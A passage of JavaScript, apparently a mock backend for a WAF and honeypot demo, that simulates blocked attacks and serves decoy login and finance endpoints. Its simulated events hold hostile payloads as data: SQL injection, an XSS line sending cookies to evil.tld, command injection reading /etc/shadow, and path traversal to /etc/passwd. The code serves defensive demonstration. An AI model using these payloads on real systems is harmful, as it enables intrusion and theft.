      sqli: { path: "/api/patients?id=1' OR '1'='1", intent: "SQL Injection", risk: 94 },
      xss: { path: "/search?q=<script>fetch('//evil.tld?c='+document.cookie)</script>", intent: "Reflected XSS", risk: 86 },
      rce: { path: "/api/export?cmd=;cat+/etc/shadow", intent: "Command Injection (RCE)", risk: 98 },
      path_traversal: { path: "/assets/../../../../etc/passwd", intent: "Path Traversal", risk: 89 },
      bot_scan: { path: "/.env", intent: "Automated Credential Scanner", risk: 78 },
    };
    const info = map[vec] || map.sqli;
    const ev = {
      method: "POST",
      path: info.path,
      intent: info.intent,
      risk_score: info.risk,
      blocked: true,
      status_code: 403,
      source_ip: "91.132.147.88",
      timestamp: nowIso(),
    };
    state.waf.total_requests += 1;
    state.waf.blocked_requests += 1;
    state.waf.total_threats_detected += 1;
    state.waf.latest_events.unshift(ev);
    return sendJson(res, 200, { ok: true, blocked: true, event: ev });
  }
  if (routePath === "/api/v1/protected/config") {
    if (method === "GET") return sendJson(res, 200, state.waf.config);
    const body = await readJsonBody(req);
    Object.assign(state.waf.config, body);
    return sendJson(res, 200, state.waf.config);
  }
  if (routePath === "/api/v1/protected/banned-ips" && method === "GET") {
    return sendJson(res, 200, { banned_ips: state.waf.banned_ips });
  }
  if (routePath === "/api/v1/protected/unban-ip" && method === "POST") {
    const body = await readJsonBody(req);
    state.waf.banned_ips = state.waf.banned_ips.filter((ip) => ip !== body.ip);
    return sendJson(res, 200, { ok: true, ip: body.ip });
  }
  if (routePath === "/api/v1/protected/export-rules" && method === "GET") {
    const fmt = String(query.format || "modsecurity");
    return sendJson(res, 200, {
      format: fmt,
      rules: `# ScleraX Autonomous WAF (${fmt})\nSecRule ARGS "@detectSQLi" "id:1001,phase:2,deny,status:403,msg:'ScleraX SQLi Block'"`,
    });
  }
  if (routePath === "/api/v1/protected/health-audit" && method === "POST") {
    return sendJson(res, 200, {
      score: 96,
      grade: "A+",
      checks: [
        { category: "OWASP A01 Broken Access Control", status: "PASS" },
        { category: "OWASP A03 Injection Defense", status: "PASS" },
        { category: "OWASP A10 SSRF Mitigation", status: "PASS" },
      ],
    });
  }

  // Sentinel & Protected Prototype Portal Traps
  const siteStatusMatch = routePath.match(/^\/api\/v1\/sentinel\/site-status\/([^/]+)$/);
  if (siteStatusMatch) {
    return sendJson(res, 200, {
      ok: true,
      site_id: siteStatusMatch[1],
      protected: true,
      waf_mode: "AUTONOMOUS_BLOCK",
      active_decoys: 5,
      blocked_threats: state.waf.blocked_requests,
    });
  }
  if (routePath === "/api/v1/auth/login" || routePath === "/login") {
    const body = await readJsonBody(req);
    return sendJson(res, 200, {
      ok: true,
      user: { username: body.username || "auditor", role: "Treasury Analyst (Decoy Sandbox)" },
      token: "decoy-jwt-sandbox",
    });
  }
  if (routePath === "/api/v1/finance/query") {
    return sendJson(res, 200, {
      ok: true,
      rows_returned: 3,
      rows: [
        { account: "TR-9012", entity: "Apex Liquidity Reserve", balance: "$4,820,000.00" },
        { account: "TR-4418", entity: "EMEA Settlement Pool", balance: "$1,910,500.00" },
        { account: "TR-7731", entity: "APACFX Clearing", balance: "$3,245,000.00" },
      ],
    });
  }
  if (routePath === "/api/v1/finance/transfer") {
    return sendJson(res, 200, { ok: true, status: "QUEUED_IN_DECOY_LEDGER", reference: `WIRE-${Date.now()}` });
  }
  if (routePath === "/api/v1/honeypot/telemetry/ingest" && method === "POST") {
    return sendJson(res, 200, { ok: true, ingested: true });
  }

  return sendJson(res, 404, { detail: `Endpoint not found: ${routePath}` });
};
